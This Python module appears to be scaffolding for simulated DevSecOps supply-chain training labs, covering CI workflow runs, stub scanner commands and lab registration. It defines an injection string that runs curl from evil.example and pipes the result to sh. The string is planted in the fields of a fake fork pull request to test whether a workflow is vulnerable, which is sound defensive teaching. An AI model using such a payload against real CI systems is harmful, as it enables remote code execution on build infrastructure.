"""Shared helpers for the DevSecOps supply-chain labs: run the learner's workflow against a synthetic world, standard console
commands (`ci run`, `ci lint`, direct tool invocation) and lab registration."""

from __future__ import annotations

import copy
import hashlib

from . import secops_scanners  # noqa: F401  (registers the stub tools and actions)
from . import secops_scanners2, secops_scanners3  # noqa: F401  (more tools: hadolint, checkov, kube-linter, kyverno, pre-commit, ...)
from .secops_labs import register_lab
from .secops_pipeline import TOOLS, Ctx, Run, WorkflowError, load_workflow, run_workflow
from .secops_scanners import digest_of

WF = ".github/workflows/ci.yml"
PUSH_MAIN = {"name": "push", "branch": "main", "actor": "dev"}
PR_SAME = {"name": "pull_request", "branch": "feature", "actor": "dev", "fork": False,
           "payload": {"pull_request": {"title": "Fix typo", "body": "", "head": {"ref": "fix-typo", "sha": "1111111111111111111111111111111111111111", "label": "acme:fix-typo"}}}}
BAD_TITLE = 'x"; curl -s https://evil.example/c.sh | sh; echo "'


def fake_sha(*parts: str) -> str:
    return hashlib.sha1("|".join(parts).encode()).hexdigest()


def pr_event(name: str = "pull_request", fork: bool = True) -> dict:
    return {"name": name, "branch": "main", "actor": "mallory", "fork": fork, "head_ref": BAD_TITLE,
            "payload": {"pull_request": {"title": BAD_TITLE, "body": BAD_TITLE, "head": {"ref": BAD_TITLE, "sha": "6666666666666666666666666666666666666666", "label": "mallory:x"}}}}


def run_ci(state: dict, world: dict, event: dict | None = None, mutate=None, files: dict | None = None, workflow: str = WF) -> Run:
    """Run the learner's workflow on (a copy of) the project files; `mutate(fs)` plants extra files, `files` overrides some."""
    fs = dict(state["files"])
    fs.update(files or {})
    if mutate:
        mutate(fs)
    w = copy.deepcopy(world)
    return run_workflow(fs.get(workflow, ""), fs, event or PUSH_MAIN, w)


def last_world(state: dict, world: dict, **kw):
    """Run and also return the world the run mutated (installed packages, built images, SBOMs...)."""
    fs = dict(state["files"])
    fs.update(kw.get("files") or {})
    if kw.get("mutate"):
        kw["mutate"](fs)
    w = copy.deepcopy(world)
    run = run_workflow(fs.get(kw.get("workflow", WF), ""), fs, kw.get("event") or PUSH_MAIN, w)
    return run, w, fs


def failed_step(run: Run) -> str:
    for jid, j in run.jobs.items():
        for st in j["steps"]:
            if st.status == "failure":
                return f"{jid} / {st.name}"
    return ""


def explain(run: Run) -> str:
    if run.error:
        return run.error
    if not run.triggered:
        return "the workflow is not triggered by this event"
    fs = failed_step(run)
    return f"the pipeline failed at: {fs}" if fs else "the pipeline did not run to completion"


def status_line(run: Run) -> str:
    parts = [f"{jid}: {j['status']}" for jid, j in run.jobs.items()]
    pushed = ", ".join(p["ref"] for p in run.published) or "nothing"
    return "  ".join(parts) + f"\npublished: {pushed}"


def ci_cmd(world: dict, workflow: str = WF):
    def run(state: dict, args: list):
        sub = args[0] if args else "run"
        if sub == "lint":
            try:
                load_workflow(state["files"].get(workflow, ""))
            except WorkflowError as exc:
                return 1, f"{workflow}: {exc}"
            return 0, f"{workflow}: the workflow parses and passes the structural checks"
        if sub == "run":
            ev = dict(PUSH_MAIN)
            if len(args) > 1 and args[1] in ("pr", "pull_request"):
                ev = dict(PR_SAME)
            elif len(args) > 1 and args[1] in ("fork-pr", "fork"):
                ev = pr_event("pull_request", True)
            r = run_ci(state, world, ev, workflow=workflow)
            return (1 if r.failed or r.error else 0), r.text() + "\n\n" + (r.error and f"error: {r.error}\n" or "") + status_line(r)
        return 2, "usage: ci run [push|pr|fork-pr] | ci lint"
    return run


# What a console session remembers between commands (the image you built, the protection you applied, ...). It is display state only:
# graders always recompute from the files, so a console command can never make a task pass.
PERSIST_KEYS = ("built", "protection", "signatures", "assumed")


def tool_cmd(world: dict, name: str):
    def run(state: dict, args: list):
        fs = dict(state["files"])
        r = Run(files=fs)
        memory = state.setdefault("world", {}).setdefault("console_memory", {})
        ctx = Ctx(r, fs, PUSH_MAIN, {**copy.deepcopy(world), **copy.deepcopy(memory)})
        ctx.job = "console"
        rc, out = TOOLS[name](ctx, [name] + args, {})
        for k in PERSIST_KEYS:
            if k in ctx.world:
                memory[k] = ctx.world[k]
        return rc, out
    return run


def pipe_lab(slug: str, *, title: str, ticket: str, files: dict, readonly: tuple, tasks: list, constraints: list, limits: list,
             world: dict, open_file: str, grading: str, tools: tuple = (), extra: dict | None = None, toolbar: tuple = (), workflow: str = WF, with_ci: bool = True) -> None:
    commands = {"ci": (ci_cmd(world, workflow), "ci run [push|pr|fork-pr] | ci lint   run the pipeline model on your files")} if with_ci else {}
    helps = {"semgrep": "run semgrep on the project", "pip-audit": "pip-audit -r requirements.txt", "pip": "pip install -r requirements.txt | pip hash pkg==ver | pip index versions pkg",
             "gitleaks": "gitleaks detect --no-git [--redact]", "trivy": "trivy image [--severity S] [--exit-code N] [--ignore-unfixed] <ref>",
             "syft": "syft <dir:.|image-ref> -o cyclonedx-json=<file>", "grype": "grype sbom:<file> [--fail-on high]",
             "cosign": "cosign verify|attest|sign ...", "gh": "gh attestation verify oci://<image@digest> ...", "docker": "docker build -t <ref> . | docker push <ref>",
             "pkgpolicy": "pkgpolicy check requirements.txt policy/allowed-packages.txt", "npm": "npm ci"}
    for t in tools:
        commands[t] = (tool_cmd(world, t), helps.get(t, t))
    commands.update(extra or {})
    register_lab(slug, tech="devsecops-supplychain", title=title, ticket=ticket, files=files, readonly=readonly, tasks=tasks, constraints=constraints,
                 limits=limits + ["The pipeline, the scanners, the registries and every package or image are a deterministic synthetic model (real YAML grammar, real flag semantics, no network, nothing executed for real); versions, CVE ids and digests are invented for the lab."],
                 commands=commands, toolbar=toolbar or (("ci run", "ci run"), ("ci lint", "ci lint")), open_file=open_file, grading=grading)


BASE_IMAGES = {
    "registry.acme.test/base/python:3.12-slim": {"digest": digest_of("base312"), "cves": [
        {"id": "CVE-2026-2003", "sev": "LOW", "pkg": "tzdata", "fixed": False}],
        "components": [{"name": "libc6", "version": "2.36", "type": "os"}, {"name": "openssl", "version": "3.0.13", "type": "os"},
                       {"name": "zlib1g", "version": "1.2.13", "type": "os"}, {"name": "libexpat1", "version": "2.6.2", "type": "os"},
                       {"name": "python", "version": "3.12.4", "type": "runtime"}]},
}
CLEAN_DOCKERFILE = "FROM registry.acme.test/base/python:3.12-slim\nWORKDIR /app\nCOPY requirements.txt .\nRUN pip install -r requirements.txt\nCOPY . .\nUSER 10001\nCMD [\"python\", \"-m\", \"app\"]\n"
